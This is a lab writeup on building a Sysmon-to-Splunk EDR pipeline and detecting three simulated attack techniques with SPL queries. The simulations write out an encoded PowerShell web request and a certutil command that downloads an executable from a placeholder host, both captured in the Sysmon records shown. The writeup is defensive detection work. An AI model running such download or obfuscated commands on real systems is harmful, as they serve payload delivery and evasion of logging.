# Writeup: Splunk EDR Lab — Sysmon + Universal Forwarder

## Objective

Build an endpoint detection and response (EDR) pipeline from scratch on a Windows Server endpoint, using Sysmon for deep telemetry and Splunk for centralized log analysis, then validate the pipeline by simulating real attack techniques and writing detection queries for each.

## Environment

- **Virtualization:** Oracle VirtualBox, Internal Network segment (shared with prior pfSense/Suricata lab)
- **Endpoint:** Windows Server (domain: master.local), hostname `winserver`
- **Telemetry sensor:** Sysmon v15.22, SwiftOnSecurity configuration (schema 4.91)
- **Log shipper:** Splunk Universal Forwarder 10.6.2.5
- **SIEM:** Splunk Enterprise 10.6.2.5, running on Kali Linux (host)

## Step-by-step process

### 1. Sysmon installation

Sysmon was installed on the Windows Server endpoint using the well-known SwiftOnSecurity configuration, which provides broad, well-tuned coverage of process creation, network connections, and file events:

```powershell
.\Sysmon64.exe -accepteula -i sysmonconfig.xml
```

Verified running state and log generation:

```powershell
Get-Service Sysmon*
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 5
```

![sysmon install forwarder restart](screenshots/01-sysmon-install-forwarder-restart.png)

### 2. Universal Forwarder configuration

The forwarder's `inputs.conf` was configured to collect five distinct Windows log channels, each routed to the `wineventlog` index:

```ini
[WinEventLog://Security]
disabled = 0
index = wineventlog

[WinEventLog://System]
disabled = 0
index = wineventlog

[WinEventLog://Application]
disabled = 0
index = wineventlog

[WinEventLog://Directory Service]
disabled = 0
index = wineventlog

[WinEventLog://Microsoft-Windows-Sysmon/Operational]
disabled = 0
index = wineventlog
renderXml = false
```

**Note:** because `renderXml = false`, Splunk assigns the sourcetype as `WinEventLog:Microsoft-Windows-Sysmon/Operational` rather than the `XmlWinEventLog:...` prefix — an important detail for writing correct SPL queries later.

![inputs conf sysmon config](screenshots/02-inputs-conf-sysmon-config.png)

### 3. End-to-end verification

A baseline search confirmed all five log sources were flowing correctly:

```spl
index="wineventlog" host="winserver" | stats count by sourcetype
```

Result: 9,854 events across `WinEventLog:Application`, `WinEventLog:Directory Service`, `WinEventLog:Microsoft-Windows-Sysmon/Operational`, `WinEventLog:Security`, and `WinEventLog:System`.

![splunk sysmon events confirmed](screenshots/07-splunk-sysmon-events-confirmed.png)

## Attack Simulations

### Attack #1 — Base64-Encoded PowerShell Command (T1059.001)

Encoded PowerShell commands are a textbook technique used by attackers and malware to obscure intent from casual log review.

```powershell
powershell.exe -EncodedCommand "SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGMAbwBtAA=="
```

(Decodes to `Invoke-WebRequest -Uri http://example.com`; failed to resolve DNS as expected in the isolated lab — this does not affect the telemetry captured.)

**Detection query:**

```spl
index="wineventlog" sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 CommandLine="*-enc*"
```

**Result:** 1 event matched. Full Sysmon record captured:

```
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CommandLine: "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgAGgAdAB0AHAAOgAvAC8AZQB4AGEAbQBwAGwAZQAuAGMAbwBtAA==
User: MASTER\Administrator
IntegrityLevel: High
Hashes: SHA256=DE96A6E699443353...
```

![attack encoded powershell](screenshots/03-attack-encoded-powershell.png)

![detection encoded powershell](screenshots/08-detection-encoded-powershell.png)

![detection encoded powershell detail](screenshots/09-detection-encoded-powershell-detail.png)

### Attack #2 — Certutil LOLBin Abuse (T1105 / T1140)

`certutil.exe` is a legitimate Windows certificate utility frequently abused by attackers to download or decode payloads — a classic "Living Off the Land Binary" (LOLBin) technique.

```powershell
certutil.exe -urlcache -split -f http://example.com/fake.exe C:\Users\Public\test.exe
```

**Detection query:**

```spl
index="wineventlog" sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 Image="*certutil.exe*"
```

**Result:** 2 events matched. Full Sysmon record captured:

```
Image: C:\Windows\System32\certutil.exe
CommandLine: "C:\Windows\system32\certutil.exe" -urlcache -split -f http://example.com/fake.exe C:\Users\Public\test.exe
ParentImage: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
TaskCategory: Process Create (rule: ProcessCreate)
```

![attack certutil lolbin](screenshots/04-attack-certutil-lolbin.png)

![detection certutil lolbin](screenshots/10-detection-certutil-lolbin.png)

![detection certutil lolbin detail](screenshots/11-detection-certutil-lolbin-detail.png)

### Attack #3 — Suspicious Parent-Child Process Chain (T1059.001)

A `cmd.exe → powershell.exe` chain is a common signature of phishing payloads (e.g., a malicious document or script launching PowerShell via cmd as an intermediary).

```powershell
cmd.exe /c "powershell.exe -NoProfile -Command Write-Host 'test from cmd child'"
```

**Detection query:**

```spl
index="wineventlog" sourcetype="WinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1 ParentImage="*cmd.exe*" Image="*powershell.exe*"
```

**Result:** 2 events matched across two separate test runs. Full Sysmon record captured:

```
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
ParentImage: C:\Windows\System32\cmd.exe
ParentCommandLine: "C:\Windows\system32\cmd.exe" /c "powershell.exe -NoProfile -Command Write-Host 'test from cmd child'"
CommandLine: powershell.exe  -NoProfile -Command Write-Host 'test from cmd child'
```

![attack cmd powershell hidden](screenshots/05-attack-cmd-powershell-hidden.png)

![attack parent child cmd](screenshots/06-attack-parent-child-cmd.png)

![detection parent child](screenshots/12-detection-parent-child.png)

![detection parent child detail](screenshots/13-detection-parent-child-detail.png)

![detection parent child cmd child](screenshots/14-detection-parent-child-cmd-child.png)

## Conclusion

- A complete EDR telemetry pipeline (Sysmon → Universal Forwarder → Splunk) was built and verified end-to-end, ingesting nearly 10,000 events from five distinct Windows log sources
- All three simulated attack techniques were successfully detected using targeted SPL queries against Sysmon's `CommandLine`, `Image`, and `ParentImage` fields
- Sysmon's richer telemetry (full command lines, parent process chains, file hashes) proved significantly more useful for detection than standard Windows Security logs alone

## Key lesson learned

Field-level visibility matters: the same `EventCode=1` (Process Create) carries vastly different detection value depending on whether `CommandLine` and `ParentImage` are captured. Sysmon's configuration — not just its presence — determines what an analyst can actually detect.

## Next steps (ideas for further development)

- Extend this EDR lab into a full **XDR** lab by ingesting network-layer telemetry (Suricata/pfSense logs) into the same Splunk instance, correlating endpoint and network events for a single attack timeline
- Build a Splunk dashboard visualizing detections by MITRE ATT&CK technique
- Add Splunk alerting (scheduled searches) to trigger on each detection query in real time
